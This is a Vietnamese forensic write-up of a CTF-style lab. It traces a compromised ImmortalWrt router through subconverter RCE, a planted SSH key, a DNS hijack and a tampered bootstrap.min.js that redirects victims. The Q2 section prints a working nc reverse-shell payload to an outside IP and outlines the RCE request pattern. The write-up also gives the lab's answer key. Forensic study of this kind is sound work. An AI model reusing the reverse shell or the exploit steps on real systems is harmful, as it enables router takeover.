# Báo cáo phân tích DFIR — Lab "Lost In Router"

**Độ khó:** Medium **Artifact cung cấp:** `router.img` (\~428MB, GPT disk image) **Công cụ sử dụng:** FTK Imager 8.3.0.27, Kali Linux (strings, grep, md5sum), Node.js (deobfuscation)

## Bối cảnh

Một nhân viên công ty mở website nội bộ, bị yêu cầu "update browser", tải một file về nhưng "không có gì xảy ra". Sau đó IT phát hiện router công ty đã bị xâm nhập. Nhiệm vụ: phân tích file ảnh đĩa `router.img` của router để trả lời 6 câu hỏi điều tra.

## Cấu trúc đĩa ban đầu

Quét bằng FTK Imager cho thấy `router.img` là một GPT disk gồm:

| Partition | Kích thước | Filesystem | Nội dung |
| --- | --- | --- | --- |
| EFI System Partition | 128MB | FAT16 | `bootaa64.efi`, `grub.cfg`, `vmlinux` — tất cả cùng mtime `9/27/2024 7:23:34` (baseline build firmware) |
| Partition 2 | 300MB | ext4 | rootfs chính của hệ điều hành router |
| Partition 128 | 0MB | — | GNU GRUB (bios\_grub) |
| \[Recovered\] Partition 1 | 128MB | FAT16 | Bản ghi trùng lặp của EFI partition qua GPT entry cũ |
| Unpartitioned Space | — | GPT | Vùng trống còn lại |

Tên file `bootaa64.efi` xác nhận kiến trúc **ARM64/aarch64**.

---

## Q1 — OS version của router

**Phương pháp:** Mở trực tiếp `/etc/openwrt_release` trong rootfs (Partition 2).

**Vì sao vào thư mục này:** `/etc` là nơi Linux (và OpenWrt/ImmortalWrt) lưu cấu hình và thông tin định danh của hệ thống, nên đây là điểm dừng đầu tiên khi cần biết router đang chạy hệ điều hành gì. File `openwrt_release` được ghi lúc build firmware, liệt kê tên bản phân phối, số phiên bản và kiến trúc (các trường `DISTRIB_*`). Thư mục `/lib/modules/5.15.167` chỉ cho biết phiên bản kernel, không phải phiên bản OS mà câu hỏi cần.

**Bằng chứng:**

```
DISTRIB_ID='ImmortalWrt'
DISTRIB_RELEASE='23.05.4'
DISTRIB_REVISION='r28061-399f9a1db3'
DISTRIB_TARGET='armsr/armv8'
DISTRIB_ARCH='aarch64_generic'
```

**Kết luận:** Router chạy **ImmortalWrt** (fork của OpenWrt), không phải OpenWrt gốc — giải thích sự hiện diện ban đầu của các rule Clash/Surge/ACL4SSR trong `/root` (ban đầu nhầm là tính năng có sẵn, sau xác minh lại là do attacker tự cài).

✅ **Đáp án Q1: `23.05.4`**

---

## Q2 — IP của máy attacker

**Phương pháp:** Sweep timestamp toàn bộ rootfs (so sánh với baseline `9/27/2024 7:23:35`) để dựng lại timeline ngày bị tấn công (`7/4/2025`), từ đó định vị các artifact đáng ngờ; sau khi xác định vector khai thác là `subconverter` (xem Q3), kiểm tra nội dung file cache của payload RCE.

**Bằng chứng:** File cache `/root/subconverter/cache/dad176d5807526bf19069ecce4f14bfe` (154 bytes) chứa payload JavaScript thực thi qua QuickJS:

```javascript
function parse(x) {
    os.exec(["sh","-c","rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 156.238.233.47 31426 >/tmp/f"],{file:"sh"})
}
```

**Phân tích:** Đây là lệnh tạo **reverse shell** (named pipe `/tmp/f` + `nc`) gửi kết nối ngược về `156.238.233.47:31426` — chính là máy chủ C2 của attacker.

✅ **Đáp án Q2: `156.238.233.47`**

---

## Q3 — CVE bị khai thác

**Phương pháp:** Ban đầu kiểm tra version các package mạng-facing (`rpcd-mod-luci`, `uhttpd`, `luci-base`) qua `/usr/lib/opkg/info/*.control`, tra cứu CVE tương ứng. Hướng này **sai** (đoán `CVE-2024-51240` — lab báo sai).

**Hướng đúng:** Qua mốc timestamp `8:08:39–8:15:01 AM` (`7/4/2025`), phát hiện `subconverter_aarch64.tar.gz` được giải nén vào `/root/subconverter` — một công cụ **không thuộc gói mặc định ImmortalWrt**. Tra cứu advisory công khai cho binary này.

**Bằng chứng:**

- Advisory: [gist.github.com/CwithW/01a726e5af709655d6ee0b2067cdae03](https://gist.github.com/CwithW/01a726e5af709655d6ee0b2067cdae03) — *"Subconverter v0.7.2 unauthorized RCE"*
- Cơ chế: attacker host 1 file JS có hàm `parse(x)` gọi `os.exec()`, rồi gửi request `GET /sub?config=<url_js>&target=clash&url=script:cache/<md5_url_js>,114514` **2 lần** — lần 1 tải file JS về cache (đặt tên theo MD5 của URL), lần 2 thực thi nó.
- Payload cache tìm được ở Q2 khớp **chính xác** với pattern RCE này.

✅ **Đáp án Q3: `CVE-2022-28927`** (Subconverter v0.7.2 Unauthorized RCE, phiên bản vá: `v0.7.2-ce8d2bd`)

---

## Q4 — Chương trình bị sửa config để persistence

**Phương pháp:** Sweep timestamp `/etc` trong rootfs, xác định các thư mục/file lệch khỏi baseline.

**Bằng chứng:** `/etc/dropbear/authorized_keys` — file **không tồn tại trong baseline firmware** (chỉ có `dropbear_ed25519_host_key` và `dropbear_rsa_host_key` gốc), được tạo mới lúc `7/4/2025 8:18:43 AM`:

```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBbrcKcmmPoh/U+5gF2lppicVGS3tvQgKEXGw2QXIPdE citlali@teyvat
```

**Phân tích:** Attacker cấy public key SSH của họ vào `dropbear` (SSH server của OpenWrt/ImmortalWrt) để **đăng nhập không cần mật khẩu**, duy trì truy cập lâu dài kể cả khi lỗ hổng RCE ban đầu bị vá.

✅ **Đáp án Q4: `dropbear`**

---

## Q5 — Host bị hijack

**Phương pháp:** Tiếp tục theo timeline `/etc`, xác định `/etc/config/dhcp` là file bị sửa **cuối cùng và mới nhất** (`8:19:56 AM`).

**Bằng chứng:**

```
config dnsmasq
    ...
    list address '/10.0.2.15/portal.r3.internal'
```

**Phân tích:** Đây là rule DNS của `dnsmasq` — mọi truy vấn DNS cho `portal.r3.internal` (trang nội bộ công ty) sẽ được router trả về IP `10.0.2.15` thay vì IP thật, tức **DNS hijack** cổ điển. Khớp hoàn toàn với mô tả kịch bản gốc ("mở website nội bộ công ty...").

✅ **Đáp án Q5: `portal.r3.internal`**

---

## Q6 — Host chứa artifact độc hại

**Các hướng đã thử và loại bỏ:**

- Tìm URL gốc của payload qua tên file cache (MD5 — hàm băm 1 chiều, không thể đảo ngược).
- `strings` + `grep` toàn bộ `router.img` (428MB, kể cả unallocated/GPT unpartitioned space) tìm domain lạ — **không tìm thấy** chuỗi domain đích ở bất kỳ đâu trên đĩa.
- Kiểm tra `/etc/crontabs`, `/root/subconverter/config`, `/root/subconverter/profiles`, `pref.toml`, `/etc/opkg/distfeeds.conf` — đều là red herring hoặc không có manh mối.

**Hướng đúng — phát hiện qua tamper trên static asset:**

So sánh timestamp các file trong `/www/luci-static/resources/bootstrap/`:

| File | Date Created/Accessed | Date Modified |
| --- | --- | --- |
| `cascade.css`, `favicon.png`, `mobile.css` | `9/27/2024` (baseline) | `9/27/2024` (baseline) |
| **`bootstrap.min.js`** | `7/4/2025 9:00:14 AM` | **`7/4/2025 3:22:05 PM`** (muộn hơn hẳn ngày tạo) |

`bootstrap.min.js` được load bởi **mọi trang LuCI** qua thẻ `<script src="/luci-static/bootstrap/bootstrap.min.js">` (thấy trong `/www/index.html` gốc). Attacker đã **ghi đè file này** bằng JavaScript bị obfuscate (`jsjiami.com.v7`).

**Giải mã (deobfuscate) payload**, loại bỏ lớp self-defending/anti-debug (các bẫy `while(true){}`, `debugger`, mã hóa base64+RC4 của bảng string), lộ ra dòng logic duy nhất có ý nghĩa:

```javascript
if (location.host === "portal.r3.internal") {
    location.href = "https://nimble-bonbon-d941a8.netlify.app/"
}
```

**Phân tích:** Khi nạn nhân truy cập `portal.r3.internal` (đã bị DNS hijack ở Q5, trỏ tới `10.0.2.15`), script độc hại này tự động chạy và **redirect trình duyệt** sang trang host trên Netlify — đây chính là nơi hiển thị thông báo "update browser" giả và phát tán file độc hại cho nạn nhân tải về.

✅ **Đáp án Q6: `nimble-bonbon-d941a8.netlify.app`**

---

## Chuỗi tấn công tổng hợp (Attack Chain)

```
1. Attacker khai thác CVE-2022-28927 trên subconverter (bị cài/chạy trên router)
   → RCE với quyền root
2. Mở reverse shell về C2: 156.238.233.47:31426
3. Cấy SSH key vào /etc/dropbear/authorized_keys → persistence dài hạn
4. Sửa /etc/config/dhcp → DNS hijack: portal.r3.internal → 10.0.2.15
5. Ghi đè /www/luci-static/resources/bootstrap/bootstrap.min.js bằng JS obfuscate
6. Khi nhân viên công ty mở portal.r3.internal (đã bị hijack):
   → script độc hại tự redirect sang nimble-bonbon-d941a8.netlify.app
   → nạn nhân thấy thông báo "update browser" giả, tải file độc hại về
```

## Timeline chi tiết (ngày 7/4/2025, baseline firmware: 9/27/2024)

| Thời gian | Sự kiện |
| --- | --- |
| 7:47:42 AM | Cụm first-boot sau khi flash/khởi động lại (uci-defaults, dnsmasq.conf, urandom.seed...) |
| 7:50:21 AM | `/etc/config/network` bị sửa |
| 7:54:47 AM | `/etc/passwd`, `/etc/shadow` bị sửa |
| 7:57:07 AM | `/etc/opkg` bị sửa (red herring — chỉ đổi mirror) |
| 8:08:39–8:15:01 AM | Giải nén `subconverter_aarch64.tar.gz` vào `/root/subconverter` |
| 8:18:43 AM | `/etc/dropbear/authorized_keys` được tạo (Q4) |
| 8:19:56 AM | `/etc/config/dhcp` bị sửa — DNS hijack (Q5) |
| 9:00:14 AM – 3:22:05 PM | `bootstrap.min.js` bị ghi đè bằng payload redirect (Q6) |



## Bài học rút ra

1. **Luôn dựng timeline bằng mtime-sweep trước khi đào sâu từng thư mục** — xác định baseline firmware sớm giúp lọc nhiễu nhanh và tránh lạc hướng vào các thay đổi vô hại (đổi mirror, first-boot).
2. **Một CVE có vẻ hợp lý về mặt lý thuyết (version-diffing) không đồng nghĩa là đáp án đúng** — cần có bằng chứng hành vi trực tiếp (payload, log, cache) xác nhận, không chỉ suy luận từ version số.
3. **Hàm băm (MD5) trong tên file cache là một chiều** — không thể dùng để truy ngược lại URL gốc nếu không có thêm nguồn bằng chứng khác (log request, hoặc chính nội dung tham chiếu tới nó).
4. **So sánh timestamp Created vs Modified trong cùng 1 thư mục** là kỹ thuật hiệu quả để phát hiện tamper trên file tĩnh (JS/CSS) vốn thường bị bỏ qua vì không nằm trong các vị trí "kinh điển" như `/etc`, `crontabs`, hay `authorized_keys`.
5. **`/tmp` trên OpenWrt/ImmortalWrt là tmpfs (RAM)** — mọi dữ liệu runtime (log, lease file) không bao giờ được ghi xuống disk image, cần loại trừ ngay từ đầu để không tốn công tìm kiếm vô ích.
